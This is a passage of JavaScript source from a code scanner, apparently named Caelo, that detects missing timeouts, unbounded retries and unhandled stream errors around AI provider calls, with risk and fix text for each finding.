      const rhs = stripStrings(a.rhs).replace(/\$\{/g, " ");
      const fromSeed = seed(a.rhs) || [...names].some((n) => nameRef(n).test(rhs)) || [...names].some((n) => a.rhs.includes("${" + n));
      if (fromSeed) for (const n of a.names) names.add(n);
    }
  }
  return names;
}
const refsAny = (expr, names) => {
  const bare = stripStrings(expr);
  for (const n of names) if (nameRef(n).test(bare) || expr.includes("${" + n) || new RegExp(`\\{${escapeRe(n)}[}.!:\\[]`).test(expr)) return n;
  return null;
};

// ---- Item 7: AI call reliability ------------------------------------------------------------------
const TIMEOUT_MARK_RE =
  /\btimeout\b|timeout_?ms|timeoutMs|abortSignal|AbortSignal|AbortController|\bsignal\s*[:=]|request_?timeout|requestTimeout|httpOptions|\bdeadline\b|Promise\.race|maxDuration|wait_for\(|fail_after\(|async_timeout|with_options\(|withOptions\(/i;
export const PROVIDER_URL_RE =
  /api\.openai\.com|api\.anthropic\.com|generativelanguage\.googleapis\.com|openrouter\.ai\/api|api\.groq\.com|api\.mistral\.ai|api\.together\.xyz|api\.deepseek\.com|api\.x\.ai|api\.perplexity\.ai/;
// Calls that generate text, not a model list or a token mint.
export const PROVIDER_GEN_RE = /chat\/completions|\/v1\/messages\b|\/v1\/responses\b|:(?:stream)?generateContent|\/completions\b|\/embeddings\b/i;
const AI_SDK_CALL_RE = /(?<![\w$.])(?:generateText|streamText|generateObject|streamObject)\s*\(/;

// The bar (settled 9 Dec 2026): a call is protected only when the wait is capped at 60 seconds or less.
// The OpenAI and Anthropic SDK default (10 minutes, retried twice, so about 30 minutes) is not
// protection on a request path or in a long-running server. Not flagged: a short maxDuration or the
// Edge runtime, local, desktop and CLI tools, one-off scripts, and scheduled jobs nobody waits on.
const CLIENT_CTOR_JS_RE = /\bnew\s+(OpenAI|AzureOpenAI|Anthropic|AnthropicBedrock|AnthropicVertex|GoogleGenAI|GoogleGenerativeAI|Groq|Mistral|Together|Cerebras)\s*\(/;
const CLIENT_CTOR_PY_RE = /(?<![\w.])(OpenAI|AsyncOpenAI|AzureOpenAI|AsyncAzureOpenAI|Anthropic|AsyncAnthropic|AnthropicBedrock|AsyncAnthropicBedrock|Groq|AsyncGroq)\s*\(|\b(genai\.GenerativeModel|genai\.Client)\s*\(/;
const SDK_DEFAULT = {
  OpenAI: "the OpenAI SDK waits up to 10 minutes per attempt and retries twice, so one request can hang for about 30 minutes",
  Anthropic: "the Anthropic SDK waits up to 10 minutes per attempt and retries twice, so one request can hang for about 30 minutes",
  Groq: "the Groq SDK waits up to a minute per attempt and retries twice",
  Google: "the Google Gen AI client sets no request timeout at all",
  Mistral: "the Mistral SDK sets no request timeout by default",
  Other: "this SDK's default timeout is minutes long",
};
const sdkWhy = (name) =>
  SDK_DEFAULT[/OpenAI|Together|Cerebras/.test(name) ? "OpenAI" : /Anthropic/.test(name) ? "Anthropic" : /Groq/.test(name) ? "Groq" : /Google|genai/.test(name) ? "Google" : /Mistral/.test(name) ? "Mistral" : "Other"];
// A cap of a minute or less: a timeout setting, an abort signal, the Edge runtime.
const SHORT_CAP_RE = /\bruntime\s*=\s*['"]edge['"]|\bruntime\s*:\s*['"]edge['"]|export const config\s*=\s*\{[^}]*runtime\s*:\s*['"](?:edge|experimental-edge)['"]/;
// Local tools, desktop apps, CLIs, one-off scripts and scheduled jobs: nobody is left waiting on a server.
const NOT_WAITED_PATH_RE = /(?:^|\/)(?:cli|bin|commands?|cron|crons|jobs?|scheduled|seed|seeds|migrations?|notebooks?|electron|desktop|tauri|extension|vscode)\/|(?:^|\/)(?:cli|seed|migrate)\.[cm]?[jt]s$|\.ipynb$/i;
const NOT_WAITED_TEXT_RE = /from ['"](?:vscode|electron|commander|yargs|@oclif\/core|ink)['"]|require\(\s*['"](?:vscode|electron|commander|yargs)['"]\s*\)|^[^\S\n]*(?:import argparse|import click|import typer|from argparse)\b|\bif __name__\s*==\s*['"]__main__['"]\s*:\s*\n(?![\s\S]*\b(?:uvicorn|app\.run|serve)\b)|\bschedule\.every\b|\bcron\.schedule\s*\(|@(?:Cron|Interval)\(|\bschedules\.task\b/m;

// The class really is the provider's SDK client (a project's own class can share the name).
const SDK_IMPORT_RE = {
  OpenAI: /['"]openai(?:\/index\.m?js)?['"]/, AzureOpenAI: /['"]openai['"]/, Anthropic: /['"]@anthropic-ai\/sdk['"]/, AnthropicBedrock: /['"]@anthropic-ai\/bedrock-sdk['"]/,
  AnthropicVertex: /['"]@anthropic-ai\/vertex-sdk['"]/, GoogleGenAI: /['"]@google\/genai['"]/, GoogleGenerativeAI: /['"]@google\/generative-ai['"]/, Groq: /['"]groq-sdk['"]/,
  Mistral: /['"]@mistralai\/mistralai['"]/, Together: /['"]together-ai['"]/, Cerebras: /['"]@cerebras\/cerebras_cloud_sdk['"]/,
};
const sdkImported = (text, name) => !SDK_IMPORT_RE[name] || SDK_IMPORT_RE[name].test(text);
/** The client's options are handed in by the caller (new X(options), new X({ ...opts })): the caller can set a timeout. */
function callerOptions(text, index) {
  const arg = inside(text, text.indexOf("(", index), 2000).trim();
  return /^[A-Za-z_$][\w$.]*$/.test(arg) || /\.\.\.\s*[A-Za-z_$]/.test(arg);
}
// A standalone script: top-level code that runs once and exits (an immediately invoked main).
const SCRIPT_RE = /^[^\S\n]*(?:\(\s*async\s*\(\s*\)\s*=>|\(\s*async\s+function\b|(?:void\s+)?main\(\s*\)(?:\s*\.catch\([^\n]*\))?;?\s*$)/m;

/**
 * The client is built but nothing ever calls through it: no method call, argument, return or export
 * (a stub whose methods all throw "not implemented", a leftover module-level client). When the file
 * also calls the provider's URL directly, the untimed call is still there, so it is not idle.
 */
function idleClient(text, index, python) {
  if (PROVIDER_URL_RE.test(text)) return false;
  const ls = text.lastIndexOf("\n", index - 1) + 1;
  const head = text.slice(ls, index);
  const m = python
    ? /^[ \t]*(?:self\.)?([A-Za-z_]\w*)\s*(?::[^=\n]+)?=\s*$/.exec(head)
    : /(?:\b(?:const|let|var)\s+|\bthis\.|^[ \t]*)([A-Za-z_$][\w$]*)\s*(?::[^=\n]+)?=\s*$/.exec(head);
  if (!m) return false;
  const name = m[1].replace(/\$/g, "\\$");
  if (new RegExp(`\\bexport\\b[^\\n]*\\b${name}\\b|\\bexports\\b[^\\n]*\\b${name}\\b|__all__[^\\n]*\\b${name}\\b`).test(text)) return false;
  for (const u of text.matchAll(new RegExp(`(?<![\\w$])${name}(?![\\w$])`, "g"))) {
    if (u.index >= ls && u.index < index) continue; // the assignment itself
    const before = text.slice(Math.max(0, u.index - 12), u.index);
    const after = text.slice(u.index + u[0].length, u.index + u[0].length + 60);
    if (/\bvoid\s+(?:this\.)?$/.test(before)) continue; // `void this.client` only silences a lint warning
    if (/^\s*[?!]?\s*:\s*[\w$.<>[\]| ]+\s*[;,\n]/.test(after)) continue; // a field's type declaration
    if (/^\s*=(?![=>])/.test(after)) continue; // another assignment
    const lineStart = text.lastIndexOf("\n", u.index - 1) + 1;
    if (/^\s*(?:import|from)\b/.test(text.slice(lineStart, u.index)) || /^\s+as\s/.test(after)) continue; // an import of a different binding
    if (/['"`/@-]$/.test(before) || /^['"`/-]/.test(after)) continue; // a module name in quotes, not the variable
    return false;
  }
  return true;
}

/** True when a maxDuration in this file caps the route at 60 seconds or less. */
function shortMaxDuration(text) {
  const m = /\bmaxDuration\s*[:=]\s*(\d+)/.exec(text);
  return !!m && parseInt(m[1], 10) <= 60;
}

// A timeout written as a plain value: None, Infinity, 600000, 10 * 60 * 1000.
const TIMEOUT_VALUE_RE = /\btimeout(_?ms)?\s*[:=]\s*(None|null|undefined|Infinity|\d[\d_]*(?:\.\d+)?(?:[ \t]*\*[ \t]*\d[\d_]*)*)(?=\s*(?:[,;)}#\n]|\/\/|$))/gi;
/** The value sets no limit, or one no shorter than the 10 minute SDK default. */
const limitsNothing = (value, ms) =>
  !/^\d/.test(value) || value.split("*").reduce((n, part) => n * Number(part.replace(/_/g, "")), 1) >= (ms ? 600_000 : 600);
/** urlopen(url, data, timeout): the third argument by position is the time limit. */
function urlopenLimited(text, open) {
  const third = (splitTop(inside(text, open, 2000), ",")[2] || "").trim();
  if (!third || /^\*|^\w+\s*=(?!=)/.test(third)) return false;
  return !/^(?:None|\d[\d_.]*)$/.test(third) || !limitsNothing(third, false);
}

function scanTimeouts(rel, text, python, add) {
  if (!isServerFile(rel, text)) return;
  // A timeout marker anywhere in the file counts as handled, except a maxDuration above a minute or a
  // timeout that limits nothing.
  let useless = false;
  const marks = text.replace(/\bmaxDuration\s*[:=]\s*(\d+)/g, (m, n) => (parseInt(n, 10) <= 60 ? "timeout" : ""))
    .replace(TIMEOUT_VALUE_RE, (m, msName, value) => {
      if (!limitsNothing(value, !python || msName)) return m;
      useless = true;
      return "";
    });
  if (TIMEOUT_MARK_RE.test(marks) || shortMaxDuration(text) || SHORT_CAP_RE.test(text)) return;
  if (NOT_WAITED_PATH_RE.test(rel) || NOT_WAITED_TEXT_RE.test(text) || (!python && SCRIPT_RE.test(text))) return;
  let hit = null;
  if (python) {
    const req = [...text.matchAll(/\b(?:requests|session)\.post\s*\(|\burllib\.request\.urlopen\s*\(/g)]
      .find((m) => !m[0].includes("urlopen") || !urlopenLimited(text, m.index + m[0].length - 1));
    const ctor = CLIENT_CTOR_PY_RE.exec(text);
    if (req && PROVIDER_URL_RE.test(text) && PROVIDER_GEN_RE.test(text)) hit = { index: req.index, what: `${req[0].replace(/\s*\($/, "")}() to the model provider`, why: "this HTTP client has no timeout at all by default" };
    else if (ctor && (ctor[2] || /^[^\S\n]*(?:from|import)\s+(?:openai|anthropic|groq)\b/m.test(text)) && !callerOptions(text, ctor.index) && !idleClient(text, ctor.index, true)) hit = { index: ctor.index, what: `${ctor[1] || ctor[2]}() client`, why: sdkWhy(ctor[1] || ctor[2]) };
  } else {
    const ctor = CLIENT_CTOR_JS_RE.exec(text);
    const url = PROVIDER_URL_RE.exec(text);
    const fetches = [...text.matchAll(/(?<![\w$.])(?:fetch|axios\.post|axios)\s*\(/g)].filter((f) => PROVIDER_GEN_RE.test(text.slice(f.index, f.index + 300)));
    const fetchAt = url && fetches.length ? fetches.reduce((a, b) => (Math.abs(b.index - url.index) < Math.abs(a.index - url.index) ? b : a)) : null;
    const sdk = AI_SDK_CALL_RE.exec(text);
    if (ctor && sdkImported(text, ctor[1]) && !callerOptions(text, ctor.index) && !idleClient(text, ctor.index, false)) hit = { index: ctor.index, what: `new ${ctor[1]}() client`, why: sdkWhy(ctor[1]) };
    else if (fetchAt) hit = { index: fetchAt.index, what: `${fetchAt[0].replace(/\s*\($/, "")}() to the model provider`, why: "this HTTP call has no timeout at all" };
    else if (sdk && /from ['"]ai['"]/.test(text)) hit = { index: sdk.index, what: `${sdk[0].replace(/\s*\($/, "")}()`, why: "the AI SDK sets no timeout unless you pass abortSignal or timeout" };
  }
  if (!hit) return;
  add("ai-reliability.no-timeout", hit.index, {
    title: "AI provider call has no timeout",
    severity: "medium",
    value: `${hit.what} with no ${useless ? "timeout under 10 minutes" : "timeout or abort signal"} in this file`,
    why: `Risk: ${hit.why}. Nothing here caps the wait at a minute or less (no timeout, abort signal, short maxDuration or Edge runtime), and this is server code that a user request or a long-running process waits on. When the provider is slow or stuck (it happens during incidents and on long outputs), each request holds a worker, a socket and the user's spinner with no end. A handful of stuck calls fills the worker pool or connection limit, so the whole app stops answering, not just the AI feature, and you still pay for the tokens of calls nobody waits for.`,
    fix: "Fix: set an explicit timeout that fits your route, for example 30 to 60 seconds: new OpenAI({ timeout: 30_000, maxRetries: 1 }) or new Anthropic({ timeout: 30_000 }), OpenAI(timeout=30) in Python, signal: AbortSignal.timeout(30_000) for fetch() (timeout: 30_000 for axios), abortSignal: AbortSignal.timeout(30_000) for the AI SDK, httpOptions: { timeout: 30_000 } for the Google Gen AI SDK, timeoutMs for Mistral, and timeout=30 for requests. Return a clear 'the AI is busy, try again' error when it fires. Prove it: a test points the client at a local server that never answers and asserts the call fails within the timeout (for example under 35 seconds) with your error message; re-run Caelo and this finding is gone.",
  });
}

const BACKOFF_RE =
  /setTimeout|\bsleep\s*\(|\bsleep\b|backoff|Backoff|\bdelay\w*\s*\(|\bwait\s*\(|retry[-_]?after|Retry-After|exponential|Math\.pow|\*\*\s*\(?\s*(?:attempt|retry|retries|i|n|tries|count)|2\s*\*\*|<<\s*(?:attempt|retry|i)|jitter|wait_exponential|wait_random|wait_fixed/i;
const RETRY_WORD_RE = /retr(?:y|ies)|attempt|tries|\btry_?count|backoff/i;

/** try { model call; return or break } catch { no return, raise or break }: the error path loops again. */
function retryShape(body, python) {
  const m = python ? /\btry\s*:([\s\S]*?)\n[ \t]*except\b[^\n]*:([\s\S]*)$/.exec(body) : /\btry\s*\{([\s\S]*?)\}\s*catch\s*(?:\([^)]*\))?\s*\{([\s\S]*)$/.exec(body);
  if (!m || !MODEL_CALL_RE.test(m[1]) || !/\breturn\b|\bbreak\b/.test(m[1])) return false;
  const handler = python ? m[2].split(/\n[ \t]*(?:else|finally)\s*:/)[0] : m[2].slice(0, matchClose("{" + m[2], 0, 4000));
  return !/\breturn\b|\bbreak\b|\braise\b|\bthrow\b/.test(handler);
}

function scanRetries(rel, text, python, add) {
  if (!AI_CALL_RE.test(text) && !MODEL_CALL_RE.test(text)) return;
  const found = [];
  // SDK retry settings with no real end. A written count under 50 (10, 40) is a cap the author chose; 50 or more
  // attempts per call, each one billable, is no cap in practice.
  for (const m of text.matchAll(/\bmax_?[Rr]etries\s*[:=]\s*(Infinity|Number\.(?:MAX_SAFE_INTEGER|POSITIVE_INFINITY)|\d+)/g)) {
    if (m[1] === "Infinity" || m[1].startsWith("Number") || parseInt(m[1], 10) >= 50) found.push({ index: m.index, kind: m[0].replace(/\s+/g, " "), problem: "cap" });
  }
  if (python) {
    // tenacity retries forever unless given stop=; backoff.on_exception retries forever without max_tries or max_time.
    for (const m of text.matchAll(/^[ \t]*@(?:tenacity\.)?retry\b(\([^\n]*\))?[^\n]*\n(?:[ \t]*@[^\n]*\n)*[ \t]*(?:async\s+)?def\s+\w+/gm)) {
      const { body } = pyBlock(text, m.index + m[0].lastIndexOf("def "));
      if (!MODEL_CALL_RE.test(body) && !AI_CALL_RE.test(body)) continue;
      const args = m[1] || "";
      // The retry package caps with tries=N (its default -1 is forever); the retrying package with stop_max_*.
      if (/\btries\s*=\s*[1-9]|\bstop_max_(?:attempt_number|delay)\s*=/.test(args)) continue;
      if (!/\bstop\s*=/.test(args)) found.push({ index: m.index, kind: "@retry with no stop=", problem: "cap" });
      else if (!/\bwait\s*=/.test(args)) found.push({ index: m.index, kind: "@retry with no wait=", problem: "backoff" });
    }
    for (const m of text.matchAll(/^[ \t]*@backoff\.on_exception\(([^\n]*)\)[^\n]*\n(?:[ \t]*@[^\n]*\n)*[ \t]*(?:async\s+)?def\s+\w+/gm)) {
      const { body } = pyBlock(text, m.index + m[0].lastIndexOf("def "));
      if ((MODEL_CALL_RE.test(body) || AI_CALL_RE.test(body)) && !/max_tries|max_time/.test(m[1])) found.push({ index: m.index, kind: "@backoff.on_exception with no max_tries or max_time", problem: "cap" });
    }
  } else {
    const u = /\bforever\s*:\s*true|\bretries\s*:\s*(?:Infinity|Number\.(?:MAX_SAFE_INTEGER|POSITIVE_INFINITY))/.exec(text);
    if (u) found.push({ index: u.index, kind: u[0], problem: "cap" });
  }
  // Hand-written retry loops around a model call.
  const loopRe = python
    ? /^[ \t]*(?:while\s+([^\n:]{1,160})|for\s+(\w+)\s+in\s+range\(([^\n]{1,80})\))\s*:/gm
    : /\bwhile\s*\(\s*([^)]{0,160})\)\s*\{|\bfor\s*\(\s*;\s*;\s*\)\s*\{()|\bfor\s*\(\s*(?:let|var)\s+(\w+)\s*=\s*[^;]{1,40};\s*([^;]{1,80});[^)]{0,60}\)\s*\{|\bdo\s*\{()/g;
  for (const m of text.matchAll(loopRe)) {
    const { body, end } = blockAt(text, m.index, python);
    if (!MODEL_CALL_RE.test(body) && !(PROVIDER_URL_RE.test(body) && /fetch\(|requests\.post|httpx/.test(body))) continue;
    if (!(python ? /\bexcept\b/ : /\bcatch\b/).test(body) || TOOL_FEEDBACK_RE.test(body)) continue;
    if (HUMAN_TURN_RE.test(body)) continue; // a chat loop that waits on a person each turn, not a retry
    const header = m[0];
    const cond = python ? m[1] || "" : m[1] || m[4] || "";
    const forever = python ? /^\s*while\s+(?:True|1|not\s)/.test(header) : /^for\s*\(\s*;|^while\s*\(\s*(?:true|1|!)/.test(header) || header.startsWith("do");
    const counted = python ? m[2] !== undefined : m[3] !== undefined;
    if (!forever && !counted && !RETRY_WORD_RE.test(cond)) continue;
    // A counted loop is a retry only when its header says so (for attempt in range(3)), not a loop over keys or items.
    // A forever loop that leaves on success (return or break) and catches errors is a retry by its shape.
    if (!RETRY_WORD_RE.test(counted ? header : header + body.slice(0, 2000)) && !(forever && retryShape(body, python))) continue;
    if (counted && !/\bbreak\b|\breturn\b/.test(body)) continue; // a loop over items, not a retry
    let tail = "";
    if (!python && header.startsWith("do")) {
      tail = text.slice(end + 1, end + 200);
      // A do block that does not end in "} while (" had its extent guessed (a regex literal can hide a
      // bracket), so its body and condition are unknown.
      if (!/^\s*while\s*\(/.test(tail)) continue;
    }
    const bounded = counted || LOOP_COND_BOUND_RE.test(cond + tail) || BODY_BOUND_RE.test(body);
    const backoff = BACKOFF_RE.test(body);
    if (bounded && backoff) continue;
    found.push({ index: m.index, kind: python ? header.trim().replace(/:$/, "") : header.replace(/\s*\{$/, ""), problem: bounded ? "backoff" : "cap" });
  }
  // A function that calls itself again from its own error handler.
  const fnRe = python
    ? /^[ \t]*(?:async\s+)?def\s+(\w+)\s*\(([^)]{0,300})\)[^\n]*:/gm
    : /\b(?:async\s+)?function\s+([A-Za-z_$][\w$]*)\s*\(([^)]{0,300})\)\s*(?::\s*[^{]{1,80})?\{|\b(?:const|let)\s+([A-Za-z_$][\w$]*)\s*=\s*async\s*\(([^)]{0,300})\)\s*(?::\s*[^=]{1,80})?=>\s*\{/g;
  for (const m of text.matchAll(fnRe)) {
    const name = m[1] || m[3];
    const params = m[2] ?? m[4] ?? "";
    // Only a body whose end is known: a guessed window can hold the caller's own retry, not this function's.
    if (!python && matchClose(text, m.index + m[0].length - 1, 40000) === -1) continue;
    if (lineSpan(text, m.index).length >= 400) continue; // packed or generated code
    const { body } = blockAt(text, m.index, python);
    if (!MODEL_CALL_RE.test(body)) continue;
    let handler = python ? /\bexcept\b[^\n]*:\s*\n([\s\S]{0,800})/.exec(body) : /\bcatch\s*(?:\([^)]*\))?\s*\{([\s\S]{0,800})/.exec(body);
    // Only the catch block itself: a self call after an empty catch {} is not made from the error path.
    if (handler && !python) {
      const open = handler.index + handler[0].length - handler[1].length - 1;
      const close = matchClose(body, open, 4000);
      if (close !== -1) handler = [handler[0], body.slice(open + 1, close)];
    }
    if (!handler || !new RegExp(`(?<![\\w$.])(?:this\\.|self\\.)?${escapeRe(name)}\\s*\\(`).test(handler[1])) continue;
    if (/attempt|retr|tries|count|depth|left|remaining|max/i.test(params) || BODY_BOUND_RE.test(body)) continue;
    found.push({ index: m.index, kind: `${name}() calls itself again from its error handler`, problem: "cap" });
  }
  // Only a missing cap is reported: a capped retry with no wait wastes a few calls, it does not run away.
  for (const f of found.filter((x) => x.problem === "cap").slice(0, 2)) {
    const cap = f.problem === "cap";
    add("ai-reliability.unbounded-retry", f.index, {
      title: cap ? "AI call is retried with no limit" : "AI call is retried immediately with no backoff",
      severity: cap ? "high" : "medium",
      value: `${f.kind}: ${cap ? "no cap on attempts" : "no wait between attempts"}`,
      why: cap
        ? "Risk: when the provider returns errors (a rate limit, an outage, a bad key, a request that is always rejected) this code keeps calling it with no end. Every attempt that reaches the model can be billed, the request never finishes, and many users at once turn one provider hiccup into a flood of calls that keeps you rate limited and runs up the bill."
        : "Risk: failed calls are repeated at once, with no pause. A 429 rate limit or a 5xx outage needs time to clear, so instant retries fail again, burn your rate limit faster, multiply billed attempts, and make the outage longer for every user.",
      fix: "Fix: retry only errors that can succeed later (429, 5xx, timeouts), at most 2 to 3 times, with exponential backoff and jitter, and honour the Retry-After header: the SDK's built-in maxRetries (default 2) already does this; in Python use tenacity with stop=stop_after_attempt(3) and wait=wait_random_exponential(max=20). Do not retry 400 or 401 errors. Prove it: a test with a fake provider that always answers 429 asserts the call gives up after the set number of attempts and that the gaps between attempts grow; re-run Caelo and this finding is gone.",
    });
  }
}

const STREAM_SRC_RE =
  /stream\s*:\s*true|stream\s*=\s*True|\.stream\s*\(|streamText\(|streamObject\(|generateContentStream\(|sendMessageStream\(|\.astream\(|\.textStream\b|\.fullStream\b|\.text_stream\b|\.partialObjectStream\b|stream_mode|\.stream_events\(/;
// A loop source that is a model stream by itself (not any .stream(), which audio and file libraries use too).
const MODEL_STREAM_SRC_RE = /\.(?:textStream|fullStream|text_stream|partialObjectStream)\b|messages\.stream\s*\(|\.astream\s*\(|stream_events\s*\(|\b(?:llm|chain|model|agent|chat|graph)\w*\s*\.\s*stream\s*\(/;
const STREAM_ERROR_RE = /\bonError\b|on_error|\.on\(\s*['"]error['"]|addEventListener\(\s*['"]error['"]/;
const SAVE_RE = /\.(?:insert|upsert|create|save|add|set|update|put|insertOne|insert_one|execute)\s*\(|\bINSERT\s+INTO\b|\.commit\(\)/;

/** Every named or inline function in the file with its block: [{ name, start, end, iife }]. */
function functionSpans(text, python) {
  const out = [];
  if (python) {
    for (const m of text.matchAll(/^([ \t]*)(?:async\s+)?def\s+(\w+)\s*\(/gm)) {
      const { end } = pyBlock(text, m.index);
      out.push({ name: m[2], start: m.index, end, iife: false });
    }
    return out;
  }
  const re = /\b(?:async\s+)?function\s*\*?\s*([\w$]*)\s*\(|(?:\b(?:const|let|var)\s+([\w$]+)\s*=\s*|([\w$]+)\s*:\s*|\(\s*)(?:async\s+)?(?:function\s*\*?\s*\w*\s*)?\([^()]*\)\s*(?::\s*[^={]{1,80})?=>\s*\{|^[ \t]*(?:(?:public|private|protected|static|override)\s+)*(?:async\s+)?(?:\*\s*)?([\w$]+)\s*\([^()]*\)\s*(?::\s*[^{;]{1,120})?\{/gm;
  for (const m of text.matchAll(re)) {
    const name = m[1] || m[2] || m[3] || m[4] || "";
    if (/^(?:if|for|while|switch|catch|with|return|function)$/.test(name)) continue;
    // function f(options: { a?: string } = {}): the body opens after the parameter list, not at its first brace.
    const params = m[0].endsWith("(") ? matchClose(text, m.index + m[0].length - 1, 4000) : -1;
    const open = text.indexOf("{", params !== -1 ? params : m.index + (m[0].length > 1 ? m[0].length - 1 : 0));
    if (open === -1) continue;
    const close = matchClose(text, open, 60000);
    if (close === -1) continue;
    // (async () => { ... })() with no .catch: an error has nowhere to go.
    const iife = /^\(\s*$/.test(m[0].slice(0, 1)) || /\(\s*(?:async\s*)?$/.test(text.slice(Math.max(0, m.index - 12), m.index));
    const called = iife && /^\s*\)\s*\(\s*\)/.test(text.slice(close + 1, close + 20)) && !/^\s*\)\s*\(\s*\)\s*\.\s*(?:catch|then)\b/.test(text.slice(close + 1, close + 40));
    out.push({ name, start: m.index, end: close, iife: called });
  }
  return out;
}

/**
 * Can an error thrown at this point reach any handler? Not from an async IIFE with no .catch, a
 * function started without await (fire and forget, create_task, a thread), or a function only
 * awaited (outside try) by such a function. Otherwise the error propagates to a caller that owns it.
 */
function detachedAt(text, index, python, fns) {
  const enclosing = (i) => fns.filter((f) => f.start < i && f.end > i).sort((a, b) => b.start - a.start)[0];
  let f = enclosing(index);
  for (let depth = 0; f && depth < 4; depth++) {
    if (f.iife) return true;
    if (!f.name) return false;
    const name = escapeRe(f.name);
    const bare = python
      ? new RegExp(String.raw`(?:create_task|ensure_future|run_coroutine_threadsafe|add_task)\(\s*(?:self\.)?${name}\b|Thread\(\s*target\s*=\s*(?:self\.)?${name}\b`)
      : new RegExp(String.raw`(?:^|[;{}]|\bvoid)[ \t]*(?:this\.)?${name}\s*\((?![^;\n]*\)\s*\.\s*(?:catch|then)\b)`, "m");
    const m = bare.exec(text);
    if (m && !(m.index >= f.start && m.index <= f.start + 200)) {
      if (!insideTry(text, m.index, python)) return true;
    }
    // Awaited by exactly one other function outside try: follow the error up one level.
    const awaited = [...text.matchAll(new RegExp(String.raw`\bawait\s+(?:this\.|self\.)?${name}\s*\(`, "g"))].filter((x) => !insideTry(text, x.index, python));
    if (awaited.length !== 1) return false;
    const up = enclosing(awaited[0].index);
    if (!up || up === f) return false;
    f = up;
  }
  return false;
}

// After an AI SDK stream loop: awaiting the result's promises rethrows the stream's error.
const SDK_RESULT_AWAIT_RE = /\bawait\s+[\w$.]+\.(?:text|output|usage|totalUsage|finishReason|response|steps|object|content|consumeStream)\b|\bawait\s+Promise\.all\(\s*\[[^\]]*\.(?:usage|finishReason|text)\b/;
const SUCCESS_MARK_RE = /\b(?:success|succeeded|done|complete|completed|finished|finali[sz]e\w*|status\s*:\s*['"](?:ready|done|complete))\b/i;

const STREAM_LOG_CALL_RE = /\b(?:logger|log|console|this\.logger|self\.logger|logging)\s*\.\s*(?:info|debug|log|warn|warning|error|trace|success)\s*\(/g;
/** The text with every logging call (logger.info(...), console.log(...)) taken out. */
function withoutLogCalls(s) {
  let out = "", last = 0;
  for (const m of s.matchAll(STREAM_LOG_CALL_RE)) {
    if (m.index < last) continue;
    const close = matchClose(s, m.index + m[0].length - 1, 4000);
    out += s.slice(last, m.index);
    last = close === -1 ? m.index + m[0].length : close + 1;
  }
  return out + s.slice(last);
}

function scanStreams(rel, text, python, add) {
  if (STREAM_ERROR_RE.test(text)) return;
  let fns = null;
  const loopRe = python ? /^[ \t]*(?:async\s+)?for\s+\w+\s+in\s+([^\n:]{1,160}):/gm : /\bfor\s+await\s*\(\s*(?:const|let|var)\s+[\w${}\s,:]+\s+of\s+([^)]{1,200})\)/g;
  const found = [];
  for (const m of text.matchAll(loopRe)) {
    const src = m[1].trim();
    let streamed = MODEL_STREAM_SRC_RE.test(src);
    let origin = src;
    if (!streamed) {
      const id = /^(?:await\s+)?([A-Za-z_$][\w$]*)/.exec(src);
      if (!id) continue;
      const before = text.slice(Math.max(0, m.index - 4000), m.index);
      const assign = [...before.matchAll(new RegExp(String.raw`(?:(?:const|let|var)\s+|^[ \t]*|\bwith\s[^\n]*\bas\s+)(?:\{[^}]*\b${escapeRe(id[1])}\b[^}]*\}|${escapeRe(id[1])})\s*(?:=(?!=)\s*([^;\n]{0,400})|:)`, "gm"))].pop();
      if (!assign) continue;
      const rhs = (assign[1] || "") + text.slice(m.index - before.length + assign.index, m.index - before.length + assign.index + 600);
      const call = MODEL_CALL_RE.exec(rhs) || AI_CALL_RE.exec(rhs);
      streamed = STREAM_SRC_RE.test(rhs) && !!call && call.index < 200; // the call is this assignment's, not a later line's
      origin = (assign[1] || "").slice(0, 400);
    }
    if (!streamed || insideTry(text, m.index, python)) continue;
    // for await (...) x += d;  with no braces: the body is that one statement.
    const headEnd = m.index + m[0].length;
    const braceless = !python && !/^\s*\{/.test(text.slice(headEnd, headEnd + 50));
    const stmtEnd = braceless ? (() => { const e = text.slice(headEnd).search(/;|\n/); return e === -1 ? text.length : headEnd + e + 1; })() : 0;
    const { body, end } = braceless ? { body: text.slice(headEnd, stmtEnd), end: stmtEnd } : blockAt(text, m.index, python);
    // A generator that yields the chunks on: a stream error is thrown to the consumer, which owns handling it.
    // Not the AI SDK's textStream or fullStream: those end quietly on an error instead of throwing.
    if (/\byield\b/.test(body) && !/textStream|fullStream/.test(origin)) continue;
    const acc = (python ? /^[ \t]*(\w+)\s*\+=/m.exec(body) : /\b([A-Za-z_$][\w$]*)\s*\+=/.exec(body)) || /\b([A-Za-z_$][\w$]*)\s*\.\s*(?:append|push)\s*\(/.exec(body);
    const after = text.slice(end, end + 1500);
    const saved = !!acc && (SAVE_RE.test(after) || /\b(?:save|store|persist|insert|upsert|update|create|write)_?\w*\s*\(/i.test(after)) && nameRef(acc[1]).test(after);
    fns ||= functionSpans(text, python);
    const host = fns.filter((x) => x.start < m.index && x.end > m.index).sort((a, b) => b.start - a.start)[0];
    const rest = text.slice(end, host ? host.end : end + 1500);
    // The AI SDK's textStream and fullStream end quietly on an error: harmful only when the code then
    // saves the partial text or reports success without awaiting the result or reading error parts.
    const sdk = !python && /textStream|fullStream/.test(origin);
    // A log line saying "completed" is for the operator, not a success reported to the user.
    const sdkSwallowed = sdk && !SDK_RESULT_AWAIT_RE.test(rest) && !/['"]error['"]/.test(body) && (SAVE_RE.test(rest) || SUCCESS_MARK_RE.test(withoutLogCalls(rest)));
    // Otherwise the error is thrown to the caller. That is a finding only when nothing can catch it, or
    // when the text is saved after the loop and the callers do not catch (checked across the project).
    const viaCaller = !sdkSwallowed && !detachedAt(text, m.index, python, fns);
    // Awaiting the AI SDK result, or reading a finish reason, is the check that the stream finished.
    if (viaCaller && (!saved || sdk || /finish_?reason|stop_?reason|finishReason|stopReason/.test(body + rest))) continue;
    found.push({ index: m.index, src: src.slice(0, 60), saved, acc: acc && acc[1], viaCaller });
  }
  for (const f of found.slice(0, 2)) {
    add("ai-reliability.stream-unhandled", f.index, {
      viaCaller: f.viaCaller,
      title: f.saved ? "A streamed AI answer is saved with no check that the stream finished" : "A streamed AI response has no error handling",
      severity: f.saved ? "medium" : "low",
      value: `loop over ${f.src} with no try/catch or onError${f.saved ? `; ${f.acc} is saved after the loop` : ""}`,
      why: f.saved
        ? `Risk: if the stream breaks halfway (a network drop, a provider error, a timeout), the loop throws or ends early, and ${f.acc} holds only part of the answer. As written, a cut-off answer is saved as if it were complete, so users later see half a reply, or the request fails with nothing saved and no message.`
